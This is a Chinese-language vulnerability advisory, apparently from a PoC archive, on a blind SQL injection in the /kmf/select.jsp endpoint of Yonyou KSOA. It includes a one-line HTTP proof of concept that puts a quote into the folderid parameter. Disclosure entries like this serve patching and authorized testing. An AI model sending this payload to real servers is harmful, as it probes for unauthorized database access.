---
title: 用友时空 KSOA /kmf/select.jsp SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 用友
product: 用友时空KSOA
published: '2026-03-13'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/xAYXbR9pKzdCjozh6jsPHdEHArV0bgyZL4s3GBbdNLNCCX_Hl7cOmwWUVmYnnVQ1YY8ILOFBUJgmWNqPqUdBbULfwhuR4ZJ29BWIf3w
references:
- https://www.sentinelone.com/vulnerability-database/cve-2026-1178/
- https://nvd.nist.gov/vuln/detail/CVE-2026-1178
- https://access.redhat.com/security/cve/cve-2026-1178
- https://github.com/advisories/GHSA-354g-gr9q-32q8
- https://cve.imfht.com/detail/CVE-2026-1178?lang=en
- https://vulnerability.circl.lu/vuln/cve-2026-1178
- https://www.redpacketsecurity.com/cve-alert-cve-2026-1178-yonyou-ksoa/
- https://avd.aquasec.com/nvd/2026/cve-2026-1178/
- https://stack.watch/product/yonyou/ksoa/
---

# 用友时空 KSOA /kmf/select.jsp SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xAYXbR9pKzdCjozh6jsPHdEHArV0bgyZL4s3GBbdNLNCCX_Hl7cOmwWUVmYnnVQ1YY8ILOFBUJgmWNqPqUdBbULfwhuR4ZJ29BWIf3w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：用友时空KSOA
- **收录日期**：2026-03-13
- **PoC 状态**：Public

## 描述

用友时空KSOA 的select接口存在 SQL 注入漏洞。攻击者可通过在 folderid 参数中插入恶意 SQL 语句，实现未授权的数据库操作。

## PoC

```http
GET /kmf/select.jsp?folderid=' HTTP/1.1
```

独立文件：[`pocs/2026/2026_用友时空-ksoa-kmf-select-jsp-sql-注入漏洞.http`](../../pocs/2026/2026_用友时空-ksoa-kmf-select-jsp-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.sentinelone.com/vulnerability-database/cve-2026-1178/
- https://nvd.nist.gov/vuln/detail/CVE-2026-1178
- https://access.redhat.com/security/cve/cve-2026-1178
- https://github.com/advisories/GHSA-354g-gr9q-32q8
- https://cve.imfht.com/detail/CVE-2026-1178?lang=en
- https://vulnerability.circl.lu/vuln/cve-2026-1178
- https://www.redpacketsecurity.com/cve-alert-cve-2026-1178-yonyou-ksoa/
- https://avd.aquasec.com/nvd/2026/cve-2026-1178/
- https://stack.watch/product/yonyou/ksoa/
